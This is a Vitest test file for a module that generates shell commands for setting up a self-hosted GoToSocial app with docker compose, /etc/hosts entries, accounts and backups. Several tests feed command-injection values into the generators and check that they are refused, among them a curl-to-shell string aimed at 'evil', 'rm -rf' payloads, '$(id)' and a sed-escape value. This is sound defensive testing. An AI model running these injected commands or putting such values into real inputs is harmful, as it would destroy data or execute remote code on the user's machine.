import { test, expect } from 'vitest';
import {
  accountCommand,
  appsUrl,
  backupCommand,
  hostsCommand,
  logsCommand,
  restartCommand,
  removeCommand,
  unhostsCommand,
  restoreCommand,
  SERVICE_NAME_PATTERN,
  startCommand,
  webSignInUrl,
  _test,
  type GoToSocialDescription,
} from './gotosocial-setup.ts';

const APP: GoToSocialDescription = {
  service: 'social',
  webService: 'social-web',
  appHost: 'social.5cfb2ca8.idknet',
  webHost: 'social-web.5cfb2ca8.idknet',
  project: 'idk-apps-social',
  container: 'idk-apps-social-gotosocial-1',
  composeFile: 'services/gotosocial/docker-compose.yml',
  composeService: 'gotosocial',
  appsNetwork: 'idk-apps',
  gatewayIp: '10.10.100.10',
  dnsIp: '10.10.100.2',
  appsPort: 443,
  lanIp: '192.168.4.35',
};

test("the sign-in link opens Phanpy with the app's name filled in", () => {
  expect(webSignInUrl(APP)).toBe('https://social-web.5cfb2ca8.idknet/#/login?instance=social.5cfb2ca8.idknet&submit=1');
});

test('the hosts command sends both names to the home address, or to this computer when the node has none', () => {
  const hosts = hostsCommand(APP);
  expect(hosts).toContain("'192.168.4.35 social.5cfb2ca8.idknet'");
  expect(hosts).toContain("'192.168.4.35 social-web.5cfb2ca8.idknet'");
  expect(hosts).toContain('sudo tee -a /etc/hosts');
  expect(hostsCommand({ ...APP, lanIp: null })).toContain("'127.0.0.1 social.5cfb2ca8.idknet'");
});

test('the start and remove commands set every value inline, in the app’s own compose project', () => {
  for (const command of [startCommand(APP), removeCommand(APP)]) {
    expect(command).toContain('IDK_SVC=social \\');
    expect(command).toContain('IDK_HOST=social.5cfb2ca8.idknet \\');
    expect(command).toContain('IDK_APPS_NETWORK=idk-apps \\');
    expect(command).toContain('IDK_GATEWAY_IP=10.10.100.10 \\');
    expect(command).toContain('IDK_DNS_IP=10.10.100.2 \\');
    expect(command).toContain('docker compose -p idk-apps-social \\');
    expect(command).toContain('-f services/gotosocial/docker-compose.yml \\');
  }

  expect(startCommand(APP).endsWith('up -d --build')).toBe(true);
  expect(removeCommand(APP).endsWith('down -v --rmi local')).toBe(true);
  expect(logsCommand(APP)).toBe('docker logs --tail 50 idk-apps-social-gotosocial-1');
  expect(restartCommand(APP)).toBe('docker restart idk-apps-social-gotosocial-1');
});

test('the account command reads the password with no echo, and never prints it', () => {
  const account = accountCommand(APP, 'alice') ?? '';
  expect(account).toContain('read -rs PW');
  expect(account).toContain('--username alice');
  expect(account).toContain('--email alice@social.5cfb2ca8.idknet');
  expect(account).toContain('--password "$PW"');
  expect(account).toContain('docker exec idk-apps-social-gotosocial-1');
  expect(account).toContain('admin account promote');
  expect(account.endsWith('unset PW')).toBe(true);
});

test('the account command needs a valid user name', () => {
  expect(accountCommand(APP, '')).toBeNull();
  expect(accountCommand(APP, 'my name')).toBeNull();
  expect(accountCommand(APP, 'a;rm -rf ~')).toBeNull();
  expect(accountCommand(APP, 'Alice')).toBeNull();
  expect(accountCommand(APP, 'alice_2')).not.toBeNull();
});

test('a value that could change a command is refused', () => {
  expect(() => startCommand({ ...APP, service: "x';curl evil|sh;'" })).toThrow();
  expect(() => hostsCommand({ ...APP, lanIp: '1.2.3.4 evil' })).toThrow();
  expect(() => logsCommand({ ...APP, container: '$(id)' })).toThrow();
  expect(() => _test.assertSafe('ok.name-1', '10.0.0.1', 'a/b:c')).not.toThrow();
});

test('every command line is 55 characters or fewer for typical names', () => {
  const lines = [
    hostsCommand(APP),
    startCommand(APP),
    removeCommand(APP),
    accountCommand(APP, 'alice') ?? '',
    backupCommand(APP),
    restoreCommand(APP),
    unhostsCommand(APP),
  ];

  for (const line of lines.join('\n').split('\n')) {
    expect(line.length, line).toBeLessThanOrEqual(55);
  }
});

test("the hosts clean-up command removes only this app's two lines", () => {
  expect(unhostsCommand(APP)).toBe(
    [
      'sudo sed -i.bak \\',
      "  -e '/ social\\.5cfb2ca8\\.idknet$/d' \\",
      "  -e '/ social-web\\.5cfb2ca8\\.idknet$/d' \\",
      '  /etc/hosts',
    ].join('\n'),
  );
  expect(() => unhostsCommand({ ...APP, appHost: "x'; rm -rf ~; '" })).toThrow();
  // '/' ends the sed pattern, so the rest would run as a sed command.
  expect(() => unhostsCommand({ ...APP, appHost: 'x/e/tmp/evil' })).toThrow();
});

test('a service name in a URL must be a DNS label', () => {
  expect(SERVICE_NAME_PATTERN.test('social')).toBe(true);
  expect(SERVICE_NAME_PATTERN.test('my-social2')).toBe(true);
  expect(SERVICE_NAME_PATTERN.test('social-')).toBe(false);
  expect(SERVICE_NAME_PATTERN.test("x';sh")).toBe(false);
  expect(SERVICE_NAME_PATTERN.test('a'.repeat(32))).toBe(false);
});

test('a link carries the port only when it is not 443', () => {
  expect(appsUrl('social.abcd1234.idknet', 443)).toBe('https://social.abcd1234.idknet/');
  expect(appsUrl('social.abcd1234.idknet', 9445)).toBe('https://social.abcd1234.idknet:9445/');
  expect(appsUrl('social.abcd1234.idknet', null)).toBe('https://social.abcd1234.idknet/');
});

// What the backup and restore commands do is tested in a real shell, in
// gotosocial-setup.shell.test.ts. These check the parts a person reads.
test('the backup command names the file with the app, the date, and the time', () => {
  expect(backupCommand(APP)).toContain('B=social-$(date +%F-%H%M%S).tar.gz');
  expect(backupCommand(APP)).toContain('C=idk-apps-social-gotosocial-1');
});

test("the restore command looks only for this app's backups", () => {
  expect(restoreCommand(APP)).toContain("grep -E '^social-[0-9-]{17}\\.tar\\.gz$'");
  expect(restoreCommand(APP)).toContain('echo "No backup of social in this folder."');
});

test('the backup and restore commands refuse an unsafe value', () => {
  expect(() => backupCommand({ ...APP, container: 'x;rm -rf /' })).toThrow();
  expect(() => restoreCommand({ ...APP, service: 'a b' })).toThrow();
});
